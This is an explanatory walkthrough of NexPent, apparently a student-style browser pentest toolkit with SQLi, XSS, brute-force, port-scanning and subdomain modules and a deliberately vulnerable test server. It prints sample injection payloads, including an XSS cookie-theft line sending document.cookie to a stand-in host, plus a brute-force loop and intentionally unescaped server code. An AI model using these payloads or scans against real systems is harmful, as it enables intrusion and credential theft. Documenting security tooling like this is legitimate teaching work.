# 🔐 NexPent — Complete Project Explanation (Like You're 5!)

> **NexPent** is a browser-based **VAPT (Vulnerability Assessment and Penetration Testing) Toolkit**. Think of it like a Swiss Army knife for hackers — but the good kind! It lets you test whether a website is safe or has weaknesses that bad guys could exploit.

---

## 🏗️ Big Picture: What Kind of Project Is This?

Before anything else — **this is a 100% browser-based tool**. There is NO server running behind NexPent itself. Everything — the UI, the scanning logic, the data storage — runs **directly inside your web browser**.

```
You open index.html → Your browser runs the app → 
App sends real HTTP requests to TARGET websites to test them
```

Think of it like this: You're a doctor (NexPent), and you check patients (target websites) for diseases (vulnerabilities). All your tools and equipment (the JS modules) are in your bag (the browser), not in a hospital (a server).

---

## 📂 Project File Structure — What Does Each File Do?

```
NexPent/
│
├── index.html          ← The entire UI of the app (13 pages in one file!)
├── styles.css          ← All styling — dark theme, animations, layout
├── app.js              ← The BRAIN — controls everything the user sees and does
│
├── modules/            ← Individual tool modules (each does one security job)
│   ├── auth.js         ← Login / Register / Profile system
│   ├── scanner.js      ← SQL Injection + XSS Scanner
│   ├── bruteforce.js   ← Login Brute-Force Tester
│   ├── portscanner.js  ← Port Scanner
│   ├── nmapscanner.js  ← Advanced Nmap-style Scanner
│   ├── subdomain.js    ← Subdomain Enumeration
│   ├── cvelookup.js    ← CVE Vulnerability Database Lookup
│   ├── codescanner.js  ← Static Code Security Analysis
│   ├── malwareanalyzer.js ← File Malware Analysis
│   ├── owaspscanner.js ← OWASP Top 10 Scanner
│   ├── aichatbot.js    ← AI Security Assistant Chatbot
│   ├── report.js       ← Report Generator
│   └── scanstore.js    ← Persistent Storage (saves scan history)
│
├── test-server/
│   └── server.js       ← A DELIBERATELY VULNERABLE server to test NexPent on!
│
├── web_scanner/        ← Python helper scripts (standalone CLI tools)
│   ├── sql_injection.py
│   ├── xss_scanner.py
│   ├── auth_tester.py
│   └── form_scanner.py
│
├── system_scanner/     ← Python port/CVE/subdomain tools (standalone CLI)
│   ├── port_scanner.py
│   ├── cve_lookup.py
│   └── subdomain_enum.py
│
└── utils/
    └── code_scanner.py ← Python static code analysis helper
```

---

## 🌐 The Frontend — `index.html` + `styles.css` + `app.js`

### `index.html` — The Entire App in One File

**Think of it like a book with 13 chapters, but only one chapter is visible at a time.**

The HTML file contains ALL 13 "pages" (called `<div class="page">`). Each page is hidden by default using CSS (`display: none`). When you click a sidebar item, JavaScript shows the right page and hides all others.

```html
<!-- All pages exist in the HTML simultaneously -->
<div id="page-dashboard" class="page active">...</div>   ← VISIBLE
<div id="page-sqli" class="page">...</div>               ← HIDDEN
<div id="page-xss" class="page">...</div>                ← HIDDEN
<div id="page-bruteforce" class="page">...</div>          ← HIDDEN
...
```

**The 13 pages are:**
1. **Dashboard** — overview, stats, history
2. **SQL Injection Scanner**
3. **XSS Detection**
4. **Brute-Force Tester**
5. **Static Code Scanner**
6. **Subdomain Enumeration**
7. **Port Scanner**
8. **CVE Lookup**
9. **Nmap Scanner**
10. **Malware Analysis**
11. **AI Security Chatbot**
12. **OWASP Top 10**
13. **Report Generator**

Each page has:
- **Input fields** (where you type the target)
- **Config options** (dropdowns, checkboxes)
- **A terminal-style output area** (where results appear)
- **A progress bar** (shows scan progress)
- **Action buttons** (Start Scan, Clear, Copy, Export)

---

### `styles.css` — Making It Look Awesome (98,414 bytes!)

This is a HUGE CSS file that creates the entire visual experience:

- **Dark hacker theme** — `#060810` background (almost black)
- **Neon cyan accent color** — `#00f0ff` (that glowing blue-green color)
- **Purple accent** — `#7c3aed`
- **Google Font: Inter** — clean, modern font
- **Glassmorphism cards** — frosted glass effect using `backdrop-filter: blur()`
- **Animations** — `fadeInUp`, `pulse`, `shimmer` effects
- **Terminal-style output** — monospace font, colored lines like a real terminal
- **Responsive sidebar** — collapses on mobile
- **Toast notifications** — pop-up alerts (success/error/warning)
- **Progress bars** — animated fill bars during scans

The CSS uses **CSS custom properties (variables)** for theming:
```css
:root {
    --accent: #00f0ff;
    --bg: #060810;
    --text: #e2e8f0;
    /* ...etc */
}
```

---

### `app.js` — The Brain of NexPent (1,598 lines!)

This is the master controller. It does NOT do any scanning itself — it **orchestrates** everything.

**Key responsibilities:**

#### 1. State Management
```javascript
const state = {
    currentPage: "dashboard",
    scanning: false,        // prevents two scans at once!
    scanData: {
        sqli: null,         // stores SQLi scan results
        xss: null,          // stores XSS scan results
        bf: null,           // stores brute-force results
        // ...etc
    },
    stats: {
        scans: 0,
        vulns: 0,
        critical: 0,
        reports: 0,
    },
    history: [],            // list of past scans
};
```
Think of `state` as the app's **memory**. Every piece of data the app needs to remember lives here.

#### 2. Navigation System
```javascript
function navigateTo(page) {
    // Hide all pages
    $$(".page").forEach(el => el.classList.remove("active"));
    // Show the target page
    $(`#page-${page}`).classList.add("active");
    // Update sidebar highlight
    // Update breadcrumb text
}
```
When you click "SQL Injection Scanner" in the sidebar → `navigateTo("sqli")` is called → the SQLi page becomes visible.

#### 3. Event Listeners for Every Button
For EACH scan module, `app.js` listens for the "Start Scan" button click:
```javascript
sqliScanBtn.addEventListener("click", async () => {
    // 1. Get user input from form fields
    const url = $("#sqliUrl").value.trim();
    
    // 2. Validate input
    if (!url) { showToast("error", "Missing Target", "..."); return; }
    
    // 3. Build config object
    const config = { url, method, level, customPayloads };
    
    // 4. Call the specialist module
    const results = await ScannerModule.runSQLiScan(config, outputEl, progressEl, ...);
    
    // 5. Update stats and history
    state.stats.scans++;
    state.stats.vulns += results.vulns.length;
    updateStats();
    addToHistory("sqli", `SQLi Scan: ${url}`, url);
    
    // 6. Show toast notification
    showToast("success", "Scan Complete", `${results.vulns.length} vulnerabilities found`);
});
```
This pattern repeats for ALL 10+ scan modules!

#### 4. Toast Notification System
```javascript
function showToast(type, title, message) {
    // Creates a colored pop-up card in the top-right corner
    // Types: "info" (blue), "success" (green), "warning" (orange), "error" (red)
    // Auto-disappears after 4 seconds
}
```

#### 5. Activity Feed
The "terminal feed" at the bottom of the Dashboard shows live messages like:
```
[INFO] SQLi scan started on http://target.com
[ALERT] SQL injection vulnerability detected!
[OK] Scan complete: 2 vulnerabilities found
```

#### 6. Stats with Number Animation
When scan count changes, the dashboard numbers animate from old value to new value smoothly (e.g., 0 → 5 counts up visually).

---

## 🔑 Authentication System — `modules/auth.js`

**Important note:** This is a **completely frontend-only auth system**. No server is involved! Passwords are stored in your browser's `localStorage`.

### How Login Works (Step by Step)

1. **User types email + password** in the login form
2. **Password is "hashed"** using a simple hash function:
   ```javascript
   function hashPass(pass) {
       let h = 0;
       for (let i = 0; i < pass.length; i++) {
           h = (Math.imul(31, h) + pass.charCodeAt(i)) | 0;
       }
       return h.toString(36); // returns something like "1kx92j"
   }
   ```
   > ⚠️ Note: This is NOT real cryptographic hashing (like bcrypt). It's a simple hash for a frontend-only educational tool. Don't use this in production!

3. **Users database** is stored in `localStorage` under key `nexpent_users`:
   ```json
   [
     { "id": 1703123456789, "name": "John", "email": "john@email.com", "password": "1kx92j" }
   ]
   ```

4. **On login**, the app checks if email + hashed password match any user in the array.

5. **Session** is saved in `sessionStorage` (clears when you close the browser tab):
   ```json
   { "id": 1703123456789, "name": "John", "email": "john@email.com" }
   ```

6. **Auth overlay** (the login/register modal) is shown on page load if no session exists.

### Register Flow
- Checks if email is already taken
- Creates new user object with `id: Date.now()` (timestamp as unique ID)
- Pushes to users array and saves back to localStorage

### Per-User Scan Data
Since auth is user-based, **each user's scan history is isolated**:
```javascript
// Storage key depends on who is logged in
"nexpent_scandata_1703123456789"  // logged-in user's scans
"nexpent_scandata_guest"          // guest's scans
```

---

## 💾 Persistent Storage — `modules/scanstore.js`

**ScanStore** is the app's filing cabinet — it saves everything so your data survives a page refresh.

### What Gets Saved
```javascript
{
    stats: { scans: 5, vulns: 12, critical: 3, reports: 1 },
    history: [
        { type: "sqli", title: "SQLi Scan: http://target.com", date: "...", time: "..." },
        // ...up to 50 entries
    ],
    scanData: {
        sqli: { target: "...", vulns: [...] },
        xss:  { target: "...", vulns: [...] },
        port: { openPorts: [...] },
        // etc.
    },
    savedAt: 1703123456789  // timestamp
}
```

### How It Works
1. After every scan → `ScanStore.addHistory(entry)` and `ScanStore.saveScanResult(type, results)` are called
2. Data is serialized to JSON and saved in `localStorage`
3. On app startup → `ScanStore.restore(state, updateStats, renderHistory)` reads it back and populates the UI

---

## 🛡️ THE SCAN MODULES — The Real Weapons!

Each module follows the **Module Pattern** in JavaScript:
```javascript
const SomeModule = (() => {
    // private variables and functions here
    
    async function doScan(config, outputEl, ...) {
        // scan logic
    }
    
    return { doScan };  // only expose what app.js needs
})();
```
The `(() => { ... })()` means "create a function and call it immediately" — this keeps everything private except what's returned.

---

### 🗄️ Module 1: SQL Injection Scanner — `modules/scanner.js`

**What is SQL Injection?** When you type something into a website's search box, it might get put into a database query like:
```sql
SELECT * FROM products WHERE name = 'laptop'
```
If you type `' OR '1'='1` instead, the query becomes:
```sql
SELECT * FROM products WHERE name = '' OR '1'='1'
```
This always returns TRUE and gives you all the data! That's SQL injection.

**How NexPent Tests For It:**

**Step 1 — Get a baseline:** First, it fetches the target URL normally (without any payloads) to see what a "normal" response looks like (size, status code).

**Step 2 — Send payloads:** It has 3 sets of payloads (basic/moderate/aggressive):
```javascript
const sqliPayloads = {
    basic: ["' OR '1'='1", "' OR 1=1--", "admin'--", ...],
    moderate: [...more payloads...],
    aggressive: [...even more payloads including UNION attacks and time-based...],
};
```

**Step 3 — Inject into URL:** For GET requests:
```
http://target.com/search?id=' OR '1'='1
```
For POST requests, the payload goes into the body.

**Step 4 — Analyze the response** using `analyzeSQLiResponse()`:
- ✅ **Error-based detection**: Does the response contain SQL error messages like `"you have an error in your SQL syntax"`, `"mysql_fetch"`, `"ORA-00933"`? → CRITICAL vulnerability!
- ✅ **HTTP 500 detection**: Server returned 500 but normally returns 200? → HIGH vulnerability!
- ✅ **Boolean-based blind**: Response size grew by >50% after OR payload? → CRITICAL!
- ✅ **UNION-based**: Response size grew after UNION SELECT? → CRITICAL!
- ✅ **Information disclosure**: Database name appeared (mysql, postgresql, etc.)? → HIGH!
- ✅ **Stack trace leak**: Exception/traceback in response? → HIGH!
- ✅ **Time-based blind**: Request timed out after SLEEP/WAITFOR payload? → HIGH!

**Fetch with Timeout:** Prevents the scan from hanging:
```javascript
function fetchWithTimeout(url, options, timeoutMs = 6000) {
    return Promise.race([
        fetch(url, options),
        new Promise((_, reject) => 
            setTimeout(() => reject(new Error("Request timeout")), timeoutMs)
        ),
    ]);
}
```
> 🏁 This uses `Promise.race()` — whichever finishes first (the fetch OR the timer) wins!

---

### 💻 Module 2: XSS Scanner — also in `modules/scanner.js`

**What is XSS?** Cross-Site Scripting. If a website shows your input back to you WITHOUT sanitizing it, and you input `<script>alert("hacked!")</script>`, that script actually RUNS in the browser! This can steal cookies, redirect users, etc.

**How NexPent Tests For It:**

Payloads for 3 types:
- **Reflected XSS**: `<script>alert("XSS")</script>`, `<img src=x onerror=alert('XSS')>`, `<svg onload=alert('XSS')>`
- **Stored XSS**: Payloads that exfiltrate data like `<script>fetch("http://evil.com?c="+document.cookie)</script>`
- **DOM-based XSS**: JavaScript URI payloads like `javascript:alert(document.domain)`

**Detection Logic (`analyzeXSSResponse`):**
1. **Direct reflection**: Does the **exact payload** appear in the response body without being HTML-encoded? → CRITICAL!
2. **Script tag reflected**: `<script>` tag in response body → CRITICAL!
3. **Event handler reflected**: `onerror=`, `onload=` in response → HIGH!
4. **Cookie theft payload**: `document.cookie` in response → CRITICAL!
5. **Partial reflection**: Multiple dangerous characters (`<`, `>`, `"`, `'`) reflected → MEDIUM!
6. **Missing security headers**: No `X-Content-Type-Options` or `X-XSS-Protection` with partial reflection → LOW!

---

### 🔑 Module 3: Brute-Force Tester — `modules/bruteforce.js`

**What is Brute-Force?** Trying many username/password combinations until one works. Like trying every key on a keyring until a door opens.

**How It Works:**

**Step 1 — Baseline:** First, send a login attempt with obviously wrong credentials (`invalid_nexpent_user_xxx`) to see what a FAILED login response looks like.

**Step 2 — Try all combinations:**
```javascript
for (const user of users) {
    for (const pass of passes) {
        const resp = await fetchLogin(url, userField, passField, user, pass);
        const result = analyzeLoginResponse(resp, body, ...);
        
        if (result.lockout) { stop! account is being protected }
        if (result.rateLimit) { slow down, server is throttling us }
        if (result.success) { FOUND! add to results }
    }
}
```

**Step 3 — Detect success** using `analyzeLoginResponse()`:
1. **HTTP 423 or 403 + "locked"** → Account lockout detected (GOOD security!)
2. **HTTP 429** → Rate limiting detected (GOOD security!)
3. **Response time suddenly 5× slower** → Rate limiting (slow-down detected)
4. **Failure keywords present** (`"invalid"`, `"incorrect"`, `"wrong"`, `"denied"`) → FAILURE (don't flag as success)
5. **HTTP 401/403** → FAILURE
6. **Success keywords in response** NOT in baseline (`"welcome"`, `"dashboard"`, `"logout"`) → SUCCESS! 🎉
7. **Redirect URL changed** to a non-login page → SUCCESS!
8. **Response size grew >50%** and no login form → SUCCESS!
9. **Set-Cookie with session/token** + no failure text → SUCCESS!

**Weak password detection:**
```javascript
function isWeakPassword(pass) {
    return pass.length < 8 || 
           /^(password|123456|admin|root|qwerty)$/i.test(pass) ||
           /^(.)\\1+$/.test(pass) || // all same chars: "aaaa"
           /^[0-9]{1,6}$/.test(pass); // short numeric: "1234"
}
```

---

### 🔌 Module 4: Port Scanner — `modules/portscanner.js`

**What is Port Scanning?** Every service on a server listens on a "port" (a numbered door). Port 80 = HTTP (websites), Port 443 = HTTPS, Port 22 = SSH, Port 3306 = MySQL, etc. If you find an unexpected open port, it might be a security risk.

**The Browser Limitation Problem:**
> Browsers can't do raw TCP socket connections (that's what Nmap does normally). So NexPent is creative — it uses `fetch()` HTTP requests as a proxy to detect open ports!

**How Port Detection Works:**

**Method 1 — HTTP Response:**
```javascript
const resp = await fetch(`http://${host}:${port}/`, {
    method: "HEAD",
    mode: "no-cors",
    signal: controller.signal,
});
// If we get ANY response (even opaque) → port is OPEN!
```

**Method 2 — Timing-based detection** (fallback):
```
< 150ms response time → CLOSED (server sent TCP RST immediately)
150ms–2000ms → OPEN (TCP handshake happened, but HTTP was refused)
> 2000ms (timeout) → FILTERED (firewall is dropping packets)
```

**Service Detection:** For open ports, fetches the full URL and reads HTTP headers:
```javascript
const server = resp.headers.get("server");     // e.g., "Apache/2.4.41"
const poweredBy = resp.headers.get("x-powered-by"); // e.g., "PHP/8.1"
```

**Known Services Database:**
```javascript
const serviceDB = {
    21:    { service: "FTP",      risk: "medium" },
    22:    { service: "SSH",      risk: "low" },
    23:    { service: "Telnet",   risk: "critical" },  // ← old and insecure!
    3306:  { service: "MySQL",    risk: "high" },
    3389:  { service: "RDP",      risk: "high" },
    27017: { service: "MongoDB",  risk: "high" },
    // ...
};
```

**Concurrency:** Scans ports in parallel batches for speed:
- Fast mode: 15 ports at once
- Normal mode: 8 ports at once
- Slow mode: 3 ports at once

---

### 🌐 Module 5: Subdomain Enumeration — `modules/subdomain.js`

**What is Subdomain Enumeration?** Big companies have many subdomains: `mail.google.com`, `api.google.com`, `dev.google.com`. Finding hidden subdomains can reveal unprotected development servers or forgotten applications.

**How NexPent Finds Them — 2 Phases:**

**Phase 1 — Certificate Transparency Logs:**
SSL certificates are public! When a company gets an HTTPS certificate, it's logged in public databases. NexPent queries `crt.sh`:
```
https://crt.sh/?q=%.target.com&output=json
```
This returns ALL subdomains that ever had a certificate! Up to 100 unique subdomains.

**Phase 2 — DNS Brute-Force via DoH:**
NexPent tries known subdomain names (`www`, `mail`, `api`, `dev`, `admin`, `beta`, ...) using **DNS-over-HTTPS**. This lets a browser make DNS queries (normally only the OS can do this):

```javascript
// Query Google's DoH service
const resp = await fetch(
    `https://dns.google/resolve?name=dev.target.com&type=A`,
    { headers: { "Accept": "application/dns-json" } }
);
const data = await resp.json();

if (data.Status === 0 && data.Answer.length > 0) {
    // Status 0 = NOERROR = domain EXISTS!
    const ipAddress = data.Answer[0].data; // e.g., "192.168.1.10"
}
// Status 3 = NXDOMAIN = domain does NOT exist
```

Falls back to Cloudflare's DoH (`cloudflare-dns.com`) if Google's fails.

**Wordlists** (the list of subdomains to try):
- **Small**: 80 common names (www, mail, api, dev, admin...)
- **Medium**: 180+ names (adds DevOps tools, infra terms, cloud services...)
- **Large**: 500+ names (adds host1-host200, server1-server50, a-z single letters...)

---

### 🔍 Module 6: CVE Lookup — `modules/cvelookup.js`

**What is a CVE?** Common Vulnerabilities and Exposures. Every known security bug has a CVE ID like `CVE-2024-6387`. A database of all known vulnerabilities in all known software.

**How NexPent Looks Them Up:**

It connects to the **NIST NVD (National Vulnerability Database) API** — a real, official government database:

```
GET https://services.nvd.nist.gov/rest/json/cves/2.0?
    cveId=CVE-2024-6387          ← search by specific ID
    OR keywordSearch=OpenSSH     ← search by keyword
    &cvssV3Severity=CRITICAL      ← filter by severity
    &pubStartDate=2024-01-01...   ← date range
    &resultsPerPage=25
```

The response comes back as JSON with full CVE details. NexPent extracts:
- **CVE ID** (e.g., CVE-2024-6387)
- **Description** (what the bug is)
- **CVSS Score** (0–10, severity rating)
- **Severity** (Critical/High/Medium/Low)
- **Affected vendor & product**
- **CWE** (type of weakness)
- **References** (links to patches, advisories)

**Fallback:** If the NVD API is down or rate-limited, NexPent falls back to a small **local database** of notable recent CVEs hardcoded in the module.

---

### 🛠️ Module 7: Static Code Scanner — `modules/codescanner.js`

**What is Static Code Analysis?** Reading source code WITHOUT running it to find dangerous patterns. Like a spell-checker but for security.

**How It Works:**
The scanner uses **Regular Expressions (regex)** to search for bad patterns in the code:

```javascript
const securityRules = {
    python: [
        { 
            id: "PY001", 
            pattern: /eval\s*\(/g,          // matches "eval(" in code
            severity: "critical", 
            title: "Dangerous eval() usage",
            desc: "eval() can execute arbitrary code. Use ast.literal_eval()",
            cwe: "CWE-95"
        },
        // ...12 more Python rules
    ],
    javascript: [ ...12 rules... ],
    php: [ ...10 rules... ],
    java: [ ...6 rules... ],
    c: [ ...7 rules... ],
};
```

**Language Auto-Detection:**
If you don't specify the language, it auto-detects:
- Has `import` / `def` → Python
- Has `<?php` / `$_GET` → PHP
- Has `public static void main` → Java
- Has `#include <` / `int main()` → C
- Otherwise → JavaScript

**Security Scoring:**
```
100 points - (20 per critical) - (12 per high) - (6 per medium) - (2 per low)
```
Score ≥ 80 = Green (safe), 50–79 = Orange (warning), < 50 = Red (dangerous)

---

### 🗺️ Module 8: Nmap Scanner — `modules/nmapscanner.js`

**What is Nmap?** The famous network mapper tool used by security professionals. NexPent's "Nmap" module is a browser-based approximation that mimics Nmap's interface and terminology.

**Timing Templates (T0–T5):**
Nmap has 6 speed settings. NexPent simulates them:
```
T0 — Paranoid  (1 port at a time, 800ms delay) → ultra-slow, IDS evasion
T1 — Sneaky    (1 port at a time, 600ms delay)
T2 — Polite    (2 ports at a time, 400ms delay)
T3 — Normal    (5 ports at a time, 200ms delay) ← default
T4 — Aggressive(10 ports at once, 100ms delay)
T5 — Insane   (20 ports at once, 40ms delay) → fastest
```

**Scan Types:**
- SYN Scan, Connect Scan, UDP, FIN, Xmas, ACK, Version Detect, OS Detection
> Note: In a browser, ALL of these are actually `fetch()` HTTP requests under the hood. The different names reflect the conceptual scan type, but the actual network method is limited to HTTP because browsers can't send raw TCP packets.

**3 Detection Phases:**
1. **Host Discovery** — Is the target even up?
2. **Port Scanning** — Which of the 28 common ports are open?
3. **OS Detection** — Read HTTP headers to guess the OS:
   - `Server: Apache/2.4.41 (Ubuntu)` → Linux Ubuntu
   - `Server: Microsoft-IIS/10.0` → Windows Server
4. **Script Scanning** — Check HTTP security headers (CSP, X-Frame-Options, HSTS...)

---

### 🦠 Module 9: Malware Analyzer — `modules/malwareanalyzer.js`

**What does it do?** Analyzes a file you upload for suspicious characteristics without sending it to any server. All analysis happens locally in the browser.

**How it analyzes files:**
- **File extension check**: Is it `.exe`, `.bat`, `.ps1`, `.vbs`? → suspicious!
- **File size analysis**: Unusual size patterns for the file type
- **Byte pattern scanning**: Reads file content as text and looks for:
  - Suspicious strings: `eval(`, `base64_decode`, `shellcode`, `CreateProcess`
  - Obfuscation patterns: long strings of hex, high entropy content
  - Known malware signatures
- **Hash calculation**: Computes an MD5-like hash of the file for identification
- **Entropy analysis**: High-entropy (very random-looking) data can indicate encrypted/packed malware

**Verdict:** CLEAN / SUSPICIOUS / MALICIOUS based on risk score (0–100)

---

### 🤖 Module 10: AI Security Chatbot — `modules/aichatbot.js`

**Is this real AI?** No! It's a **rule-based chatbot** with pre-written responses. It's very smart-looking but works based on keyword matching and pattern matching, NOT a real LLM.

**How it works:**
```javascript
function processQuery(text, scanData) {
    // Check what keywords are in the user's message
    if (text.includes("sql") || text.includes("injection")) {
        // Return canned response about SQL injection
        // PLUS reference actual scan data if available!
    }
    if (text.includes("analyze") && text.includes("scan")) {
        // Look at state.scanData and generate a summary of all completed scans
    }
    // ...etc
}
```

The chatbot CAN access your actual scan results and give advice based on what was found. For example, if SQLi found 3 vulnerabilities, asking "analyze my scan results" will summarize them.

---

### 🔝 Module 11: OWASP Scanner — `modules/owaspscanner.js`

**What is OWASP Top 10?** The Open Web Application Security Project publishes the 10 most critical web security risks every few years (A01–A10).

NexPent's OWASP scanner tests a target URL against ALL 10 categories:
1. A01: Broken Access Control
2. A02: Cryptographic Failures
3. A03: Injection (SQLi, XSS, etc.)
4. A04: Insecure Design
5. A05: Security Misconfiguration
6. A06: Vulnerable Components
7. A07: Authentication Failures
8. A08: Software Integrity Failures
9. A09: Logging Failures
10. A10: SSRF (Server-Side Request Forgery)

For each category, it makes targeted fetch() requests to detect indicators, then shows findings with severity (Critical/High/Medium/Low), evidence of what was found, and remediation advice.

---

### 📄 Module 12: Report Generator — `modules/report.js`

**What does it generate?** A professional HTML report of all completed scans.

**How it works:**
1. `app.js` calls `ReportModule.generateHTMLReport(config, state.scanData)`
2. It takes the stored scan results and builds a styled HTML document
3. The HTML includes: cover page, executive summary, risk assessment card, table of contents, detailed findings for each scan module
4. The report uses inline CSS (so it's self-contained — no external files needed)
5. For download: creates a `Blob`, generates a temporary URL, clicks a fake `<a>` tag to trigger download

---

## 🎯 The Test Server — `test-server/server.js`

**This is the most important supporting piece!** It's a **deliberately vulnerable** Node.js/Express server for testing NexPent against a real (but controlled) target.

**Run it with:** `cd test-server && npm install && node server.js`  
**Access at:** `http://localhost:3001`

### What Vulnerabilities Are Intentionally Built In:

| Vulnerability | Where | How to Test in NexPent |
|---|---|---|
| **SQL Injection** | `/search?id=` | SQLi scanner → `http://localhost:3001/search?id=1` |
| **Reflected XSS** | `/search?q=` | XSS scanner → param: `q` |
| **Stored XSS** | `/guestbook` (POST) | Manual or OWASP scanner |
| **Brute-force (no lockout)** | `/login` (POST) | Brute-force → username: `username`, password: `password` |
| **CORS wildcard** | All routes | Nmap script scan |
| **Missing security headers** | All routes | Nmap script scan |
| **IDOR** | `/api/users/:id` | OWASP scanner |
| **Exposed `.env`** | `/.env` | OWASP scanner |
| **Stack trace exposure** | `/error` | OWASP scanner |
| **Directory listing** | `/assets/` | OWASP scanner |
| **Path traversal** | `/file?name=` | OWASP scanner |
| **Admin without auth** | `/admin` | OWASP scanner |
| **Server version disclosure** | All headers | Nmap scanner |

**The SQLi simulation** is realistic — when you send `' OR '1'='1`:
```javascript
if (id.includes("'") || id.includes('"') || id.includes("--")) {
    return res.status(500).send(`
        <h2>Database Error</h2>
        <p>You have an error in your SQL syntax near '${id}' at line 1</p>
        <pre>mysql_fetch_array(): supplied argument is not a valid MySQL result...
        SQLSTATE[42000]: Syntax error or access violation</pre>
    `);
}
```
This triggers NexPent's error signature detection!

---

## 🔗 How Frontend & Backend Integrate — The Complete Flow

```
┌─────────────────────────────────────────────────────────────────┐
│                    USER'S BROWSER                                │
│                                                                  │
│  ┌──────────┐    ┌──────────┐    ┌────────────────────────┐    │
│  │index.html│────│styles.css│    │      app.js             │    │
│  │(13 pages)│    │(UI theme)│    │  (Controller/Brain)     │    │
│  └──────────┘    └──────────┘    └────────┬───────────────┘    │
│                                            │ calls              │
│                              ┌─────────────▼────────────────┐   │
│                              │    Modules (Specialists)      │   │
│                              │  scanner.js   bruteforce.js  │   │
│                              │  portscanner  nmapscanner    │   │
│                              │  subdomain    cvelookup      │   │
│                              │  codescanner  malwareanalyzer│   │
│                              │  owaspscanner aichatbot      │   │
│                              │  report       scanstore      │   │
│                              └──────────────┬───────────────┘   │
│                                             │ fetch()           │
└─────────────────────────────────────────────┼───────────────────┘
                                              │ HTTP Requests
                              ┌───────────────▼──────────────┐
                              │     EXTERNAL SERVICES         │
                              │                              │
                              │  Target Website              │
                              │  (e.g. http://localhost:3001)│
                              │                              │
                              │  NIST NVD API (CVEs)         │
                              │  Google DoH (DNS)            │
                              │  Cloudflare DoH (DNS)        │
                              │  crt.sh (SSL certificates)   │
                              └──────────────────────────────┘
```

### Step-by-Step Integration Example (SQLi Scan)

1. **User** types `http://localhost:3001/search?id=1` in the SQLi URL box
2. **HTML form** has `id="sqliUrl"` input field
3. **`app.js`** listens for `sqliScanBtn` click → reads value from `#sqliUrl`
4. **`app.js`** builds a `config` object and calls `ScannerModule.runSQLiScan(config, ...)`
5. **`scanner.js`** (`ScannerModule`) runs the actual scan:
   - Fetches baseline from `http://localhost:3001/search?id=1`
   - Loops through 20–35 SQLi payloads
   - For each payload: `fetch("http://localhost:3001/search?id=' OR '1'='1")`
   - **test-server** receives the request → detects the quote → returns SQL error message
   - **`scanner.js`** reads the response body → finds "sql syntax" error → marks as CRITICAL
6. **`scanner.js`** returns `results` object back to `app.js`
7. **`app.js`** updates `state.scanData.sqli = results`
8. **`app.js`** calls `updateStats()` → dashboard numbers animate
9. **`app.js`** calls `ScanStore.addHistory(...)` → saves to localStorage
10. **`app.js`** calls `showToast("error", "SQL Injection Scan Complete", "2 vulnerabilities found")`
11. **`app.js`** updates the activity feed at the bottom

---

## 🐍 Python Files — `web_scanner/` and `system_scanner/`

These are **standalone command-line Python scripts** — they are NOT called by the JavaScript frontend. They're alternative/legacy tools that do similar things but run in a terminal:

- `web_scanner/sql_injection.py` — Python-based SQLi tester (uses `requests` library)
- `web_scanner/xss_scanner.py` — Python XSS tester
- `web_scanner/auth_tester.py` — Python login brute-force tester
- `web_scanner/form_scanner.py` — Python HTML form scanner
- `system_scanner/port_scanner.py` — Python port scanner (uses `socket` — real TCP!)
- `system_scanner/cve_lookup.py` — Python CVE lookup (similar to JS module)
- `system_scanner/subdomain_enum.py` — Python subdomain enumerator

**Why have both?** The Python tools are likely the original/first version of NexPent. The JavaScript browser-based version is v2.0 — more user-friendly with a GUI.

---

## 🧩 How Each Module Talks to the Screen (Terminal Output)

Every module has its own `addLine()` function that creates colored terminal output:
```javascript
function addLine(container, type, time, msg) {
    const line = document.createElement("div");
    line.className = `terminal-line ${type}`;
    //             ↑ types: info, success, warning, error, vuln, found, system
    line.innerHTML = `<span class="time">${time}</span><span class="msg">${msg}</span>`;
    container.appendChild(line);
    container.scrollTop = container.scrollHeight; // auto-scroll to bottom
}
```

CSS colors each type:
- `terminal-line.info` → cyan color
- `terminal-line.success` → green color  
- `terminal-line.warning` → orange color
- `terminal-line.error` / `.vuln` → red color
- `terminal-line.found` → bright yellow/gold
- `terminal-line.system` → grey (system messages)

---

## 📊 Summary — The NexPent Architecture in One Sentence

> **NexPent is a single-page web application where `index.html` provides 13 tool pages, `styles.css` makes it look like a professional dark-mode hacker dashboard, `app.js` acts as the central controller that listens for user actions and delegates work to 13 specialist JavaScript modules, each module sends real `fetch()` HTTP requests to the target website or external APIs, analyzes the real responses for security vulnerabilities, returns structured results back to `app.js`, which then updates the UI, saves everything to `localStorage` via `ScanStore`, and provides a test server (`test-server/server.js`) with intentional vulnerabilities to demonstrate all scanning capabilities.**

---

## 🔑 Key Technical Concepts Used

| Concept | Where Used | Purpose |
|---|---|---|
| **IIFE (Immediately Invoked Function Expression)** | All modules | Encapsulation, preventing global scope pollution |
| **async/await** | All scanners | Non-blocking HTTP requests |
| **Promise.race()** | Timeout handling | Kill slow requests after timeout |
| **Promise.all()** | Port scanner | Scan multiple ports in parallel |
| **fetch() API** | All modules | Make HTTP requests from browser |
| **localStorage** | Auth + ScanStore | Persist data across refreshes |
| **sessionStorage** | Auth | Session that dies when tab closes |
| **DNS-over-HTTPS** | Subdomain module | Make DNS queries from browser |
| **Blob + URL.createObjectURL** | Reports + Export | Client-side file download |
| **FileReader API** | Code Scanner + Malware | Read uploaded files in browser |
| **Regular Expressions** | Code Scanner | Pattern matching for security rules |
| **AbortController** | All scanners | Cancel in-flight fetch requests |
| **CSS Custom Properties** | styles.css | Theming system |
| **CSS Animations** | styles.css | Smooth UI transitions |

---

*This document covers every single file and every significant function in the NexPent VAPT Toolkit.*
